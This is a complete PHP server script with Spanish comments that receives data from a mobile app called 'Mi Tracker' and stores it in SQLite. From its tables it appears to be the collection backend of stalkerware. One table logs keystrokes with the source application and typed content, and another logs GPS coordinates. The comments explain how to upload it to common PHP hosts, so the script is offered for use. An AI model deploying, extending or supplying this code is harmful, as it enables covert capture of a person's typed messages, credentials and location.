<?php
// Endpoint para recibir los datos de la app "Mi Tracker".
// Uso: sube este archivo a tu hosting PHP (con SQLite habilitado, algo común en
// Hostinger, Ionos, o en local con XAMPP) y pon en la app la URL completa, por
// ejemplo:  https://tudominio.com/receive.php?token=TU_SECRETO

header('Content-Type: application/json');

// Cambia este token por uno propio. Debe coincidir con el que pongas en la URL de la app.
$TOKEN = 'CAMBIAME';

if (($_GET['token'] ?? '') !== $TOKEN) {
    http_response_code(403);
    echo json_encode(['ok' => false, 'error' => 'token invalido']);
    exit;
}

$body = file_get_contents('php://input');
$data = json_decode($body, true);
if (!is_array($data)) {
    http_response_code(400);
    echo json_encode(['ok' => false, 'error' => 'json invalido']);
    exit;
}

$db = new PDO('sqlite:' . __DIR__ . '/datos.db');
$db->setAttribute(PDO::ATTR_ERRMODE, PDO::ERRMODE_EXCEPTION);
$db->exec('CREATE TABLE IF NOT EXISTS teclado (
    id INTEGER PRIMARY KEY AUTOINCREMENT,
    fecha TEXT, app TEXT, contenido TEXT
)');
$db->exec('CREATE TABLE IF NOT EXISTS gps (
    id INTEGER PRIMARY KEY AUTOINCREMENT,
    fecha TEXT, lat REAL, lon REAL, acc REAL
)');

$n = 0;
foreach (($data['teclado'] ?? []) as $k) {
    $st = $db->prepare('INSERT INTO teclado (fecha, app, contenido) VALUES (?,?,?)');
    $st->execute([$k['fecha'] ?? '', $k['aplicacion'] ?? '', $k['contenido'] ?? '']);
    $n++;
}
foreach (($data['gps'] ?? []) as $g) {
    $st = $db->prepare('INSERT INTO gps (fecha, lat, lon, acc) VALUES (?,?,?,?)');
    $st->execute([$g['fecha'] ?? '', $g['lat'] ?? 0.0, $g['lon'] ?? 0.0, $g['acc'] ?? 0.0]);
    $n++;
}

echo json_encode(['ok' => true, 'registros' => $n]);